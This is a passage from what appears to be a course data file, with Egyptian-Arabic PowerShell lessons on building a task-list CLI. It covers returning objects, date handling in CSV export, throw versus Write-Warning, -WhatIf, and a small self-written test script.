
## ٦. فخ صغير: التواريخ

في الـ CSV، [[created]] طلع [[12/23/2026 9:21:28 PM]] مش [[2026-12-23T21:21:28...]] اللي خزّناها.

**ليه؟** [[ConvertFrom-Json]] في 7 بيشوف نص شكله ISO 8601 فبيحوّله لـ [[datetime]] حقيقي تلقائيًا ([[(.\task.ps1 list)[0].created.GetType().Name]] طلعت [[DateTime]])، و [[Export-Csv]] بيعرض الـ datetime بصيغة الجهاز. في 5.1 نفس السطر طلع [[String]]: مفيش تحويل، والـ CSV فيه النص زي ما هو.

| | حلو ولا وحش |
|---|---|
| تقدر تكتب [[$t.created -gt (Get-Date).AddDays(-7)]] | حلو جدًا: تقارن وتطرح تواريخ من غير [[Parse]] |
| العرض بيتغيّر بلغة الجهاز | مزعج لو عايزه ثابت |

لو عايزه ثابت في التصدير:

~~~powershell
.\task.ps1 list | Select-Object id, text, @{n='created'; e={ ([datetime]$_.created).ToString('o') }} | Export-Csv t.csv
~~~

~~~text أول صف في الـ CSV (PowerShell 7.7 و 5.1، اتشغّل فعلًا)
"1","اكتب التقرير","2026-12-23T21:38:18.8224966+02:00"
~~~

[[@{n=...; e={...}}]] عمود محسوب: [[n]] الاسم و [[e]] التعبير. و [[[datetime]]] قبل [[$_.created]] عشان السطر يشتغل في النسختين: في 7 هو تاريخ أصلًا، وفي 5.1 نص بيتحوّل. من غيرها، [[$_.created.ToString('o')]] في 5.1 طلّع العمود **فاضي** (جرّبناها).

---

## الخلاصة

- **رجّع objects، متطبعش نصوص.** الفرق سطر واحد والمكسب كل أدوات PowerShell.
- [[Write-Host]] للرسايل بس؛ البيانات بتضيع لو عدّت منه.
- متحطش [[Format-Table]] جوه الأداة — ده قرار اليوزر.
- [[Where-Object]] ليها شكل مختصر (خاصية عامل قيمة) وشكل كامل بـ [[{ $_ }]] للشروط المركّبة.
- [[Sort-Object a, b]] بترتب بعمودين، و [[$false]] قبل [[$true]].
- لفّ كل فلتر بـ [[@( )]] عشان فخ العنصر الواحد.
- [[ConvertFrom-Json]] بيحوّل تواريخ ISO لـ [[datetime]] لوحده.`,
          lines: [
            R`دالة أمر [[list]]. بتستخدم [[$Tag]] و [[$Open]] من parameters السكربت، ودورها ترجّع objects مش تطبع جدول، عشان اللي مناديها يقرر يعمل بيها إيه.`,
            R`بنقرا كل المهام من الملف. لو فيه مهمة واحدة هتوصل object مش قايمة، وده مش مشكلة هنا لأننا مش هنعمل [[+]]، وكل فلترة تحت ملفوفة في [[@( )]].`,
            R`لو اليوزر كتب [[-Tag work]] بنسيب المهام اللي خاصية [[tag]] بتاعتها [[work]] بس. ده الشكل المختصر لـ [[Where-Object]]: اسم الخاصية والعامل والقيمة من غير [[{ }]] ولا [[$_]]. و [[-eq]] مش حساسة لحالة الحروف، فـ [[Work]] زي [[work]].`,
            R`[[$Open]] switch: لو اليوزر كتب [[-Open]] بنسيب اللي لسه مخلصتش. هنا الشكل الكامل: [[$_]] هو المهمة الحالية الداخلة من الـ pipeline، و [[-not $_.done]] بتبقى [[True]] للي [[done]] بتاعها [[False]]. في 7 الشكل المختصر [[Where-Object -Not done]] شغال، بس في 5.1 بيرمي إن [[-Not]] ambiguous، فالكتلة أضمن.`,
            R`بيرتّب بعمودين: [[done]] الأول ([[False]] قبل [[True]]، فالمفتوحة فوق)، وجوه كل مجموعة بالـ [[id]]. ومن غير [[Write-Host]] ولا [[Format-Table]] الـ objects بتطلع من الدالة زي ما هي، فتقدر تكمّل بـ [[Where-Object]] أو [[Export-Csv]]، والجدول بيتعمل بس لما توصل للشاشة.`,
            R`قفلة [[Get-Task]].`
          ]
        },

        {
          cmd: "مشروع ٢ — done و rm والأخطاء",
          pre: ["ps/مشروع ٢ — رجّع objects مش نصوص", "ps/-WhatIf و -Confirm", "ps/Get-FileHash"],
          ref: [
            { t: "Microsoft Learn: about_Throw", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_throw" },
            { t: "Microsoft Learn: Write-Warning", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/write-warning" },
            { t: "Microsoft Learn: about_Functions_Advanced_Methods", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_functions_advanced_methods" },
            { t: "Microsoft Learn: Get-FileHash", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/get-filehash" },
          ],
          title: "تعدّل وتمسح، وترمي رسالة مفيدة لما الرقم مش موجود",
          learn: R`تعدّل عنصر وتمسح عنصر، وترجّع كود خروج مختلف لكل نوع فشل.`,
          out: R`الأداة بترد صح لما تطلب رقم مش موجود.`,
          use: {
            prog: R`كود الخروج هو الـ status code بتاع الـ CLI: صفر نجاح، وكل رقم تاني معناه حاجة محددة.`,
            work: R`الأداة اللي بترجّع صفر دايمًا مش ينفع تتحط في سكربت، لأن محدش هيعرف نجحت ولا لأ.`,
          },
          desc: R`فاضل التعديل والحذف. والجديد هنا هو **التعامل مع المدخل الغلط**: اليوزر هيكتب [[done -Id 99]] ومفيش مهمة بالرقم ده.

القاعدة: **دوّر الأول، وتأكد، وبعدين عدّل.**

[[$hit = $tasks | Where-Object id -eq $Id]] بتدوّر.
[[if (-not $hit) { throw "مفيش مهمة رقمها $Id" }]] بتوقف برسالة **فيها الرقم** اللي اليوزر كتبه. الرسالة اللي بتقول «غلط» من غير تفاصيل ملهاش قيمة.
[[if ($hit.done) { Write-Warning "..."; return }]] الحالة اللي مش خطأ بس مش عايزين نكررها: [[Write-Warning]] مش [[throw]].

وبعد كده [[$hit.done = $true]] — **وبتشتغل على الأصل**، لأن [[$hit]] إشارة لنفس الـ object اللي في [[$tasks]] مش نسخة منه. فـ [[Write-Store -Tasks $tasks]] بتحفظ التعديل.

والحذف بيشتغل بالعكس: [[@($tasks | Where-Object id -ne $Id)]] — خد كل حاجة **ما عدا** دي.

والاتنين وراهم [[ShouldProcess]]، فـ [[-WhatIf]] بتشتغل عليهم.

وفي الآخر بيرجّعوا [[$hit]]: المهمة اللي اتعدّلت أو اتمسحت، كـ object زي أي حاجة في الأداة.`,
          example: R`function Complete-Task {
    $tasks = Read-Store
    $hit = $tasks | Where-Object id -eq $Id
    if (-not $hit) { throw "مفيش مهمة رقمها $Id" }
    if ($hit.done) { Write-Warning "#$Id خلصانة أصلًا"; return }
    if (-not $PSCmdlet.ShouldProcess("#$Id $($hit.text)", 'done')) { return }
    $hit.done = $true
    Write-Store -Tasks $tasks
    $hit
}

function Remove-Task {
    $tasks = Read-Store
    $hit = $tasks | Where-Object id -eq $Id
    if (-not $hit) { throw "مفيش مهمة رقمها $Id" }
    if (-not $PSCmdlet.ShouldProcess("#$Id $($hit.text)", 'remove')) { return }
    Write-Store -Tasks @($tasks | Where-Object id -ne $Id)
    $hit
}`,
          flag: "script",
          try: R`جرّب [[.\task.ps1 done -Id 99]] على ملف فيه تلات مهام بس. وبعدين [[.\task.ps1 rm -Id 1 -WhatIf]] وبعدها [[.\task.ps1 list]] واتأكد إن المهمة لسه موجودة.`,
          practice: [
            { lvl: 'سريع', t: R`[[try { .\task.ps1 done -Id 99 } catch { $_.Exception.Message }]].`, done: R`بيطبع [[مفيش مهمة رقمها 99]] بس، من غير الـ error الأحمر الطويل: الرقم اللي كتبته موجود في الرسالة.`, sol: R`~~~powershell
try { .\task.ps1 done -Id 99 } catch { $_.Exception.Message }
~~~

~~~text الناتج (PowerShell 7.7 و 5.1 نفس الناتج)
مفيش مهمة رقمها 99
~~~

**ليه سطر واحد؟** الـ [[throw]] جوه [[task.ps1]] عمل error بيوقف، والـ [[catch]] اللي عندك مسكه قبل ما PowerShell يعرضه. [[$_]] جوه [[catch]] هو الـ ErrorRecord كله (السطر والملف والنوع)، و [[.Exception.Message]] هي الجملة اللي كتبناها في [[throw]] بس.

ودي الطريقة اللي أي سكربت تاني هيستخدم بيها أداتك: يمسك الخطأ ويقرا الرسالة ويقرر. وعشان كده الرسالة لازم تبقى مفهومة لوحدها وفيها الرقم اللي اتكتب.` },
            { lvl: 'تطبيق', t: R`[[.\task.ps1 done -Id 1]] مرتين، وخد [[(Get-FileHash $store).Hash]] قبل التانية وبعدها.`, done: R`التانية بتطبع تحذير [[#1 خلصانة أصلًا]] بالأصفر، والـ hash قبل وبعد زي بعض بالظبط: الملف متلمسش خالص.`, sol: R`~~~powershell
.\task.ps1 add 'اكتب التقرير' | Out-Null
$store = "$env:LOCALAPPDATA\task-tool\tasks.json"
.\task.ps1 done -Id 1 | Format-Table id, text, done -AutoSize
$before = (Get-FileHash $store).Hash
.\task.ps1 done -Id 1
$after = (Get-FileHash $store).Hash
"قبل: $($before.Substring(0,16))..."
"بعد: $($after.Substring(0,16))..."
"زي بعض: $($before -eq $after)"
~~~

~~~text الناتج (PowerShell 7.7)
id text         done
-- ----         ----
 1 اكتب التقرير True

WARNING: #1 خلصانة أصلًا
قبل: CF61E931999BABEA...
بعد: CF61E931999BABEA...
زي بعض: True
~~~

**التحذير بالأصفر** ومفيش error: المرة التانية مش فشل، المهمة أصلًا خلصانة.

**والـ hash زي ما هو**، يعني الملف متكتبش خالص (حتى نفس المحتوى لو اتكتب تاني كان ممكن يغيّر الـ BOM أو المسافات، بس هنا مفيش كتابة أصلًا). السبب ترتيب السطور في [[Complete-Task]]: [[if ($hit.done) { Write-Warning ...; return }]] قبل [[Write-Store]]، فالدالة بترجع قبل ما توصل للحفظ.

[[Get-FileHash]] بيحسب SHA256 لمحتوى الملف. هو أحسن من إنك تقارن وقت التعديل، لأنه بيقولك المحتوى اتغيّر ولا لأ.

في 5.1 (بعد تصليحات 5.1) نفس التحذير ونفس النتيجة [[زي بعض: True]]. الـ hash نفسه رقم تاني ([[4ED1E9394188EF75...]]) لأن الملف اتكتب في وقت تاني وبمسافات 5.1.` },
            { lvl: 'تحدي', t: R`خلي [[rm]] ياخد أكتر من رقم ([[-Id 1, 2, 99]])، والقاعدة: «الكل أو ولا حاجة». لو أي رقم مش موجود مفيش ولا مهمة تتمسح.`, done: R`[[rm -Id 1, 2, 99]] بيرمي رسالة فيها [[99]] و [[list]] بعدها فيه كل المهام. و [[rm -Id 1, 2]] بيمسحهم الاتنين في كتابة واحدة للملف، والـ ids الباقية زي ما هي، و [[-WhatIf]] بيطبع سطر لكل واحدة.`, sol: R`غيّر نوع [[$Id]] في [[param()]] لـ [[int[]]] عشان يقبل أكتر من رقم، واكتب [[Remove-Task]] كده:

~~~powershell
function Remove-Task {
    $tasks = Read-Store
    $missing = @($Id | Where-Object { $_ -notin $tasks.id })
    if ($missing) { throw "مفيش مهام بالأرقام دي: $($missing -join ', ') (ومفيش حاجة اتمسحت)" }
    $hits = @($tasks | Where-Object id -in $Id)
    $go = @($hits | Where-Object { $PSCmdlet.ShouldProcess("#$($_.id) $($_.text)", 'remove') })
    if ($go.Count -eq 0) { return }
    Write-Store -Tasks @($tasks | Where-Object id -notin $go.id)
    $go
}
~~~

~~~powershell
1..4 | ForEach-Object { .\task.ps1 add "مهمة $_" | Out-Null }
.\task.ps1 rm -Id 1, 2, 99
(.\task.ps1 list).id -join ','
.\task.ps1 rm -Id 1, 2 -WhatIf
(.\task.ps1 list).id -join ','
.\task.ps1 rm -Id 1, 2 | Format-Table id, text -AutoSize
(.\task.ps1 list).id -join ','
(.\task.ps1 add 'جديدة').id
~~~

~~~text الناتج (PowerShell 7.7)
Exception: C:\Users\student\lab\task.ps1:83
Line |
  83 |  … $missing) { throw "مفيش مهام بالأرقام دي: $($missing -join ', ') (ومف …
     |                ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
     | مفيش مهام بالأرقام دي: 99 (ومفيش حاجة اتمسحت)

1,2,3,4
What if: Performing the operation "remove" on target "#1 مهمة 1".
What if: Performing the operation "remove" on target "#2 مهمة 2".
1,2,3,4

id text
-- ----
 1 مهمة 1
 2 مهمة 2

3,4
5
~~~

**«الكل أو ولا حاجة»** جاي من الترتيب: بنحسب الأرقام الناقصة **قبل** أي حذف، ولو فيه واحد ناقص بنرمي. فـ [[1,2,3,4]] فضلت زي ما هي بعد [[-Id 1, 2, 99]]. لو كنا بنمسح واحدة واحدة ونقف لما نلاقي رقم غلط، كان [[1]] و [[2]] هيتمسحوا والأمر يقول إنه فشل، واليوزر ميعرفش إيه اللي حصل.

**[[$_ -notin $tasks.id]]**: [[$tasks.id]] بتطلّع قايمة بكل الأرقام (member enumeration)، و [[-notin]] بتقول هل الرقم مش فيها.

**[[-WhatIf]] طبع سطر لكل مهمة** لأن [[ShouldProcess]] بيتنادى جوه [[Where-Object]] مرة لكل واحدة. ومع [[-Confirm]] ده معناه سؤال لكل مهمة، واللي يقول له [[N]] مبيتمسحش. و [[$go]] هي اللي اليوزر وافق عليها بس.

**كتابة واحدة للملف** في الآخر بـ [[Where-Object id -notin $go.id]]، مش كتابة لكل مهمة. والـ ids الباقية [[3,4]] زي ما هي، وأول [[add]] بعدها خد [[5]] (أكبر موجود + ١).

في 5.1 (بعد تصليحات 5.1) نفس الناتج بالظبط، والرسالة بالشكل القديم: [[مفيش مهام بالأرقام دي: 99 (ومفيش حاجة اتمسحت)]] وتحتها [[At C:\Users\student\lab\task.ps1:83 char:21]].` },
          ],
          sol: R`~~~text الناتج (PowerShell 7.7، اتشغّل فعلًا)
PS> .\task.ps1 done -Id 99
Exception: C:\Users\student\lab\task.ps1:72
Line |
  72 |      if (-not $hit) { throw "مفيش مهمة رقمها $Id" }
     |                       ~~~~~~~~~~~~~~~~~~~~~~~~~~~
     | مفيش مهمة رقمها 99

PS> .\task.ps1 rm -Id 1 -WhatIf
What if: Performing the operation "remove" on target "#1 اكتب التقرير".

PS> (.\task.ps1 list).Count
3
~~~

**الرسالة فيها الرقم [[99]]**، فاليوزر عارف على طول إنه كتب رقم مش موجود (مش إن الأداة بايظة).

و [[-WhatIf]] طبعت العملية والهدف، والعدد فضل **٣**: محصلش حذف.

ولاحظ إن الـ [[What if]] بتعرض نص المهمة كمان ([[#1 اكتب التقرير]])، فانت متأكد إنك بتمسح اللي قاصده مش رقم غلط.`,
          deep: {
            why: R`أغلب الوقت اللي بيضيع في أدوات الترمنال سببه رسالة خطأ ملهاش معنى. «حصل خطأ» مش رسالة. «مفيش مهمة رقمها 99» رسالة.`,
            how: R`**[[throw]] مقابل [[Write-Warning]] مقابل [[Write-Error]]:**

| | امتى | بيوقف؟ |
|---|---|---|
| [[throw]] | العملية مستحيلة | أيوه |
| [[Write-Error]] | العملية فشلت بس ممكن نكمّل على غيرها | حسب [[$ErrorActionPreference]] |
| [[Write-Warning]] | حاجة مش مثالية بس مش فشل | لأ |

عشان كده [[-Id 99]] بترمي، و «خلصانة أصلًا» بتحذّر.

**[[$hit]] إشارة مش نسخة:**

~~~powershell
$hit = $tasks | Where-Object id -eq $Id
$hit.done = $true
Write-Store -Tasks $tasks     # التعديل موجود في $tasks
~~~

[[Where-Object]] **مبينسخش** الـ objects، بيرجّع إشارات لنفسها. فتعديل [[$hit]] بيعدّل العنصر اللي جوه [[$tasks]].

ده مريح هنا، بس خد بالك منه: لو كنت عايز نسخة مستقلة، لازم تعملها بنفسك.

**الحذف بالعكس:**

~~~powershell
@($tasks | Where-Object id -ne $Id)
~~~

[[-ne]] بدل [[-eq]]: «كل حاجة ما عدا دي». أنضف من إنك تلف وتبني قايمة جديدة.

**ليه [[$hit]] في الآخر؟**

عشان الأداة تفضل متسقة: كل أمر بيرجّع object.

~~~powershell
$done = .\task.ps1 done -Id 1
"خلّصت: $($done.text)"
~~~

**[[-Id]] من غير قيمة افتراضية:** لو اليوزر كتب [[done]] من غير [[-Id]]، [[$Id]] هتبقى [[0]]، ومفيش مهمة بالرقم ده، فالرسالة هتطلع «مفيش مهمة رقمها 0». مقبول. والأنضف إنك تستخدم parameter sets تخلي [[-Id]] إجباري مع [[done]] و [[rm]] بس.`,
            when: "أي أمر بياخد معرّف من اليوزر: id، أو اسم، أو مسار.",
            mistakes: R`[[throw "خطأ"]] من غير تفاصيل. حط القيمة اللي سببت المشكلة في الرسالة.

وتعدّل وتحفظ من غير ما تتأكد إن العنصر موجود، فتكتب ملف ناقص.

وتفتكر إن [[Where-Object]] بينسخ. هو بيرجّع إشارات.

وتستخدم [[throw]] لحاجة مش خطأ (زي «خلصانة أصلًا»)، فالسكربت يقف من غير داعي.`
          },
          teach: R`## الفكرة

التعديل والحذف سهلين. الجزء اللي بيفرق هو **إيه اللي بيحصل لما اليوزر يكتب رقم مش موجود**.

الناتج من تشغيل حقيقي على ويندوز 11 / PowerShell 7.7.

---

## ١. [[Complete-Task]]: الترتيب هو الدرس

~~~powershell
function Complete-Task {
    $tasks = Read-Store
    $hit = $tasks | Where-Object id -eq $Id
    if (-not $hit) { throw "مفيش مهمة رقمها $Id" }
    if ($hit.done) { Write-Warning "#$Id خلصانة أصلًا"; return }
    if (-not $PSCmdlet.ShouldProcess("#$Id $($hit.text)", 'done')) { return }
    $hit.done = $true
    Write-Store -Tasks $tasks
    $hit
}
~~~

~~~text الترتيب
١. اقرا
٢. دوّر
٣. موجود؟     لأ  →  throw
٤. خلصانة؟    أيوه →  warn وارجع
٥. -WhatIf؟   أيوه →  ارجع
٦. عدّل
٧. احفظ
٨. رجّع
~~~

**التحقق قبل التعديل دايمًا.** غير كده ممكن تحفظ ملف وانت مش عارف عملت إيه.

---

## ٢. الرسالة اللي فيها معلومة

~~~powershell
.\task.ps1 done -Id 99
~~~

~~~text الناتج (اتشغّل فعلًا)
Exception: C:\Users\student\lab\task.ps1:72
Line |
  72 |      if (-not $hit) { throw "مفيش مهمة رقمها $Id" }
     |                       ~~~~~~~~~~~~~~~~~~~~~~~~~~~
     | مفيش مهمة رقمها 99
~~~

### قارن

| الرسالة | اليوزر يفهم إيه |
|---|---|
| [[حصل خطأ]] | ولا حاجة: مش عارف إيه اللي غلط ولا يصلّحه إزاي |
| [[Task not found]] | أنهي واحدة؟ الرسالة مقالتش الرقم اللي اتدوّر عليه |
| [[مفيش مهمة رقمها 99]] | كتب رقم غلط، يشوف [[list]] |

**حط القيمة اللي سببت المشكلة في الرسالة.** تكلفتها [[$Id]] في النص.

> PowerShell كمان بيوريك **السطر** اللي رمى، ودي من [[throw]] مجانًا.

---

## ٣. [[throw]] ولا [[Write-Warning]]؟

~~~powershell
if (-not $hit)  { throw "مفيش مهمة رقمها $Id" }
if ($hit.done)  { Write-Warning "#$Id خلصانة أصلًا"; return }
~~~

| الحالة | التصرف | ليه |
|---|---|---|
| المهمة مش موجودة | [[throw]] | العملية **مستحيلة** |
| المهمة خلصانة أصلًا | [[Write-Warning]] + [[return]] | العملية **مش محتاجة** |

التانية مش فشل. اليوزر طلب حاجة هي أصلًا متحققة. تنبهه وتمشي.

| الأمر | الشكل | بيوقف؟ |
|---|---|---|
| [[throw]] | أحمر | أيوه |
| [[Write-Error]] | أحمر | حسب [[$ErrorActionPreference]] |
| [[Write-Warning]] | أصفر | لأ |

---

## ٤. الحتة الذكية: [[$hit]] إشارة مش نسخة

~~~powershell
$hit = $tasks | Where-Object id -eq $Id
$hit.done = $true
Write-Store -Tasks $tasks
~~~

لاحظ إننا عدّلنا [[$hit]]، وحفظنا [[$tasks]].

**ليه ده شغال؟** لأن [[Where-Object]] **مبينسخش**. بيرجّع إشارة لنفس الـ object اللي جوه [[$tasks]].

~~~text
$tasks  ──→  [ {id:1} , {id:2} , {id:3} ]
                           ↑
$hit    ───────────────────┘        نفس الـ object، مش نسخة
~~~

فـ [[$hit.done = $true]] بتغيّر العنصر اللي في القايمة.

> خد بالك من دي في الاتجاه التاني: لو كنت عايز تعدّل من غير ما تأثر على الأصل، لازم تنسخ بنفسك.

---

## ٥. [[Remove-Task]]: الفلتر بالعكس

~~~powershell
Write-Store -Tasks @($tasks | Where-Object id -ne $Id)
~~~

| | |
|---|---|
| للتعديل | [[Where-Object id -eq $Id]] — هات دي |
| للحذف | [[Where-Object id -ne $Id]] — هات **كل حاجة ما عدا** دي |

سطر واحد. مفيش لوب ولا [[RemoveAt]] ولا فهارس.

و [[@( )]] حواليها لنفس فخ العنصر الواحد: لو فضلت مهمة واحدة بعد الحذف، من غيرها الملف هيتكتب object مش array.

---

## ٦. [[-WhatIf]] شغالة على الاتنين

~~~powershell
.\task.ps1 rm -Id 1 -WhatIf
~~~

~~~text الناتج (اتشغّل فعلًا)
What if: Performing the operation "remove" on target "#1 اكتب التقرير".
~~~

~~~powershell
(.\task.ps1 list).Count
~~~

~~~text الناتج (اتشغّل فعلًا)
3
~~~

**العدد فضل ٣.** محصلش حذف.

ولاحظ إن الهدف فيه **نص المهمة** مش الرقم بس:

~~~powershell
$PSCmdlet.ShouldProcess("#$Id $($hit.text)", 'remove')
~~~

وده مقصود: [[#1]] لوحدها مبتقولكش إنت بتمسح إيه. [[#1 اكتب التقرير]] بتقولك.

---

## ٧. وبيرجّعوا object برضه

آخر سطر في الاتنين [[$hit]]:

~~~powershell
$done = .\task.ps1 done -Id 1
"خلّصت: $($done.text)"
~~~

كل أمر في الأداة بيرجّع object. الاتساق ده بيخلي اللي بيستخدمها ميتفاجأش.

---

## الخلاصة

- الترتيب: اقرا ← دوّر ← تحقق ← [[ShouldProcess]] ← عدّل ← احفظ ← رجّع.
- حط القيمة اللي سببت المشكلة في رسالة الخطأ: [[مفيش مهمة رقمها 99]].
- [[throw]] للمستحيل، [[Write-Warning]] للمش-محتاج.
- [[Where-Object]] بيرجّع **إشارات** مش نسخ، فتعديل الناتج بيعدّل الأصل.
- الحذف = [[Where-Object -ne]] وإعادة الحفظ.
- خلي [[ShouldProcess]] يعرض حاجة يعرفها اليوزر (النص) مش الرقم بس.`,
          lines: [
            R`دالة أمر [[done]]. بتاخد رقم المهمة من [[$Id]] بتاع السكربت وبتعلّمها إنها خلصت.`,
            R`بنقرا كل المهام، لأن الحفظ بعدين بيكتب القايمة كاملة؛ لو قرينا المهمة دي بس كنا هنمسح الباقي وإحنا بنحفظ.`,
            R`بندوّر على المهمة اللي [[id]] بتاعها يساوي [[$Id]]. [[$hit]] هيبقى المهمة نفسها لو لقاها، أو [[$null]] لو ملقاش.`,
            R`مفيش مهمة بالرقم ده: [[$null]] قيمته [[False]] فـ [[-not]] بتخليها [[True]]. بنوقف برسالة فيها الرقم اللي اتكتب، عشان اليوزر يعرف غلط في إيه بدل «Task not found» وخلاص.`,
            R`لو المهمة خلصانة أصلًا ده مش خطأ يستاهل نوقف عشانه، فبنطبع تحذير أصفر بـ [[Write-Warning]] ونرجع من غير ما نكتب في الملف. الـ [[;]] بتفصل الأمرين في نفس السطر.`,
            R`بوابة [[-WhatIf]] قبل التعديل، والهدف فيه رقم المهمة ونصها زي [[#2 اشتري لبن]]، عشان اليوزر يتأكد إنها المهمة اللي يقصدها.`,
            R`بنعلّم المهمة إنها خلصت. [[$hit]] مش نسخة: هو نفس الـ object اللي جوه [[$tasks]] (الـ objects بتتنقل كإشارة)، فالتعديل بيظهر في القايمة كلها من غير ما ندوّر عليها تاني.`,
            R`بنحفظ القايمة كاملة وفيها التعديل. بنبعت [[$tasks]] كلها مش [[$hit]] بس، وإلا الملف كان هيبقى فيه المهمة دي لوحدها.`,
            R`بنرجّع المهمة بعد التعديل كـ object، فاللي ناداها يشوف [[done : True]] أو يكمّل بيها في pipeline.`,
            R`قفلة [[Complete-Task]].`,
            R`دالة أمر [[rm]]: نفس الشكل بالظبط، بس بدل ما تعدّل المهمة بتشيلها من القايمة.`,
            R`بنقرا كل المهام، لأن الحذف معناه نكتب القايمة من غير المهمة دي.`,
            R`بندوّر على المهمة الأول قبل أي حذف، عشان نعرف هي موجودة ولا لأ، ونستخدم نصها في رسالة التأكيد.`,
            R`نفس رسالة [[done]] بالظبط وفيها الرقم. من غير السطر ده [[rm]] لرقم مش موجود كان هيكتب نفس الملف تاني ويسكت، واليوزر يفتكر إنه مسح حاجة.`,
            R`بوابة [[-WhatIf]] و [[-Confirm]] للحذف، وده أهم مكان ليها لأن الحذف مالوش رجوع. الهدف فيه النص، فالتأكيد بيقول اسم المهمة مش رقمها بس.`,
            R`[[-ne]] = لا يساوي، فالفلتر بيسيب كل المهام ما عدا اللي رقمها [[$Id]]. و [[@( )]] بتضمن إنها قايمة حتى لو فضلت مهمة واحدة أو ولا مهمة، فالملف يتكتب array (فاضي لو مسحت آخر مهمة).`,
            R`بنرجّع المهمة اللي اتمسحت كـ object، فتعرف بالظبط إيه اللي اتشال، وتقدر ترجّعها بـ [[add]] لو مسحتها بالغلط.`,
            R`قفلة [[Remove-Task]].`
          ]
        },

        {
          cmd: "مشروع ٢ — اختبر أداتك",
          pre: ["ps/مشروع ٢ — done و rm والأخطاء", "ps/$LASTEXITCODE"],
          ref: [
            { t: "Microsoft Learn: about_Try_Catch_Finally", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_try_catch_finally" },
            { t: "Microsoft Learn: about_Script_Blocks", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_script_blocks" },
            { t: "Microsoft Learn: about_Language_Keywords", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_language_keywords" },
            { t: "Microsoft Learn: New-Guid", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/new-guid" },
          ],
          title: "سكربت بيشغّل أداتك ويقولك نجحت ولا لأ",
          learn: R`تكتب اختبارات بتشتغل لوحدها وبتقولك إيه اللي اتكسر.`,
          out: R`تعدّل في الأداة وانت مطمن إن حاجة متكسرتش.`,
          use: {
            prog: R`الاختبار مش رفاهية: هو اللي بيخليك تعدّل من غير خوف. ومن غيره كل تعديل مقامرة.`,
            cs: R`الاختبار بيوصّف السلوك المتوقَّع بشكل تنفيذي — توثيق بيفشل لما يبقى كداب.`,
          },
          desc: R`آخر خطوة، وهي اللي بتخليك تعدّل في الأداة وانت مرتاح: **سكربت اختبارات**. بيشغّل الأداة بكل حالاتها على ملف مؤقت، ويقارن النتيجة باللي متوقع، ويطبع ملخص.

وهنا بيظهر مكسب قرار أخدناه في الخطوة الأولى: **[[-StorePath]] كـ parameter**. من غيره كل اختبار كان هيكتب في مهامك الحقيقية.

[[$store = Join-Path ([System.IO.Path]::GetTempPath()) "task-test-$(New-Guid).json"]] ملف مؤقت باسم فريد لكل تشغيل، فالاختبارات متأثرش على بعض.

ودالتين صغيرتين بس:
[[Check]] بتاخد اسم و script block، بتشغّله، وبتعد النجاح والفشل.
[[Should-Be]] بتقارن وبترمي رسالة فيها المتوقع والفعلي.

وفي الآخر [[exit]] بكود، عشان الاختبارات تنفع في CI أو في [[&&]].

**وده مش بديل عن Pester** (مكتبة الاختبارات الرسمية، وبتتسطب بـ [[Install-Module Pester]]). بس هو بيعلّمك الفكرة من غير أي تسطيب، والأهم: **بيخليك تكتب اختبارات النهارده** بدل ما تأجلها.`,
          example: R`$tool  = Join-Path $PSScriptRoot 'task.ps1'
$store = Join-Path ([System.IO.Path]::GetTempPath()) "task-test-$(New-Guid).json"
$pass = 0; $fail = 0

function Check {
    param([string]$Name, [scriptblock]$Body)
    try {
        & $Body
        $script:pass++
        Write-Host "  ok   $Name" -ForegroundColor Green
    } catch {
        $script:fail++
        Write-Host "  FAIL $Name -> $($_.Exception.Message)" -ForegroundColor Red
    }
}

function Should-Be {
    param($Actual, $Expected, [string]$What = 'value')
    if ($Actual -ne $Expected) { throw "$What : expected '$Expected' got '$Actual'" }
}

Check 'add بيرجّع المهمة بـ id = 1' {
    $t = & $tool add 'first' -Tag work -StorePath $store
    Should-Be $t.id 1 'id'
}

Check 'WhatIf مبيمسحش' {
    & $tool rm -Id 2 -StorePath $store -WhatIf | Out-Null
    Should-Be @(& $tool list -StorePath $store).Count 2 'count'
}

Remove-Item $store -Force -ErrorAction SilentlyContinue
Write-Host "$pass نجحوا، $fail فشلوا"
exit ($fail -gt 0 ? 1 : 0)`,
          flag: "script",
          try: R`شغّل سكربت الاختبارات، وبعدين **كسّر الأداة عن قصد**: غيّر [[return 1]] في [[New-Id]] لـ [[return 5]]، وشغّل الاختبارات تاني. أنهي اختبار هيقع؟`,
          practice: [
            { lvl: 'سريع', t: R`شغّل [[.\test-task.ps1]] وبعده [[$LASTEXITCODE]].`, done: R`آخر سطر [[N نجحوا، 0 فشلوا]] و [[$LASTEXITCODE]] بـ ٠، وملف الـ store المؤقت اتمسح (مفيش [[task-test-*.json]] في [[$env:TEMP]]).`, sol: R`~~~powershell
.\test-task.ps1
"exit: $LASTEXITCODE"
"ملفات task-test في TEMP: $(@(Get-ChildItem $env:TEMP -Filter 'task-test-*.json').Count)"
~~~

~~~text الناتج (PowerShell 7.7)
store: C:\Users\student\lab\tmp\task-test-01a2a450-9cbd-7d42-84a8-6418809900a3.json
  ok   الليستة فاضية في الأول
  ok   add بيرجّع المهمة بـ id = 1
  ok   الـ id بيزيد
  ok   التاج الافتراضي general
  ok   الفلترة بالتاج
  ok   done بيعلّم المهمة
  ok   -Open بيخفي الخلصانة
What if: Performing the operation "remove" on target "#2 second".
  ok   WhatIf مبيمسحش
  ok   rm بيمسح
  ok   id مش موجود بيرمي خطأ
  ok   stats بيعدّ صح

11 نجحوا، 0 فشلوا
exit: 0
ملفات task-test في TEMP: 0
~~~

(فولدر [[TEMP]] في المعمل كان متوجّه لـ [[C:\Users\student\lab\tmp]]؛ على جهازك هيبقى [[C:\Users\<اسمك>\AppData\Local\Temp]].)

**[[$LASTEXITCODE]] بـ [[0]]** لأن آخر سطر في الاختبار [[exit]] بالرقم ده لما [[$fail]] صفر. وده اللي بيخلي [[.\test-task.ps1 && git commit]] يكمّل.

